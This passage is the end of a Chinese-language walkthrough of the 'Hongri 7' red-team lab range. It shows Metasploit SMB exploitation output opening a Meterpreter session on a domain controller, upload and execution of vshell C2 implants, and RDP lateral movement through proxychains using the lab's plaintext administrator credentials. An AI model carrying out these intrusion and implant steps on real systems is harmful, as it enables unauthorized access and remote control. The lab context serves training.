[+] 192.168.93.30:445 - Service start timed out, OK if running a command or non-service executable...
[*] 192.168.93.30:445 - Removing the service...
[+] 192.168.93.30:445 - Successfully removed the service
[*] 192.168.93.30:445 - Closing service handle...
[*] Started bind TCP handler against 192.168.93.30:4444
[*] Sending stage (232006 bytes) to 192.168.93.30
[*] Meterpreter session 1 opened (192.168.113.154:45679 -> 192.168.113.154:1003) at 2026-06-15 08:17:33 -0400

meterpreter > dir
Listing: C:\Windows\system32
============================

Mode              Size      Type  Last modified              Name
----              ----      ----  -------------              ----
040777/rwxrwxrwx  0         dir   2013-08-22 10:53:38 -0400  0409
040777/rwxrwxrwx  0         dir   2013-08-22 19:48:47 -0400  0804

```

之后我们就利用vshell生成一个新的windows正向连接使其上线到vsehll上

```
meterpreter > upload /home/kali/Desktop/4444.exe C:\\4444.exe
[*] Uploading  : /home/kali/Desktop/4444.exe -> C:\4444.exe
[*] Uploaded 3.94 MiB of 3.94 MiB (100.0%): /home/kali/Desktop/4444.exe -> C:\4444.exe
[*] Completed  : /home/kali/Desktop/4444.exe -> C:\4444.exe
meterpreter > shell
Process 2884 created.
Channel 2 created.
Microsoft Windows [�汾 6.3.9600]
(c) 2013 Microsoft Corporation����������Ȩ����

C:\Windows\system32>cd /
cd /

C:\>4444.exe
4444.exe

```

我们执行之后在vshell上建立正向连接连接即可

![image-20260615202839076](./红日7靶场WP/image-20260615202839076-1781531155830-18.png)

![image-20260615202846383](./红日7靶场WP/image-20260615202846383-1781531155830-21.png)

成功上线了域控

我们可以在域控中即可找到flag

```
C:\>type C:\flag.txt
hr7test12340okm9ijn
C:\>
```

# 第五台

由于前面我们发现192.168.93.40这台机器开启了3389端口那么我们可以利用前面获取到的明文账号密码直接进行连接或者和第四台域控一样利用smb服务的永恒之蓝进行连接

 proxychains4 -f /tmp/proxychains_rdp.conf xfreerdp /v:192.168.93.40:3389 /u:administrator /p:Whoami2021 /d:WHOAMIANONY /cert-ignore /clipboard

这里我们尝试使用远程连接

![image-20260615204235640](./红日7靶场WP/image-20260615204235640-1781531155830-19.png)

```
proxychains4  -f /tmp/proxychains_rdp.conf rdesktop -d WHOAMIANONY -u administrator -p Whoami2021 192.168.93.40:3389 -r disk:share=/home/kali/Desktop         //使用该指令共享文件夹将vshell生成的正向连接上传到机器中
```

![image-20260615205253043](./红日7靶场WP/image-20260615205253043-1781531155830-20.png)

上传到机器后

![image-20260615205320786](./红日7靶场WP/image-20260615205320786-1781531155830-22.png)

单击启动5555.exe即可建立正向连接成功上线

# 总结

该靶机的攻击路径图如下：

![image-20260615211449261](./红日7靶场WP/image-20260615211449261-1781531155830-23.png)

红日7靶机的考点十分经典有redis的未授权登录、docker逃逸、oa系统的漏洞、和smb永恒之蓝漏洞。

本次靶场使用的无境靶场的在线靶场所以其中上线c2的操作都是使用的正向连接，这也是我第一次使用vshell，综合来说vshell确实更加适合新手其图形界面和他简单化的操作都很好。

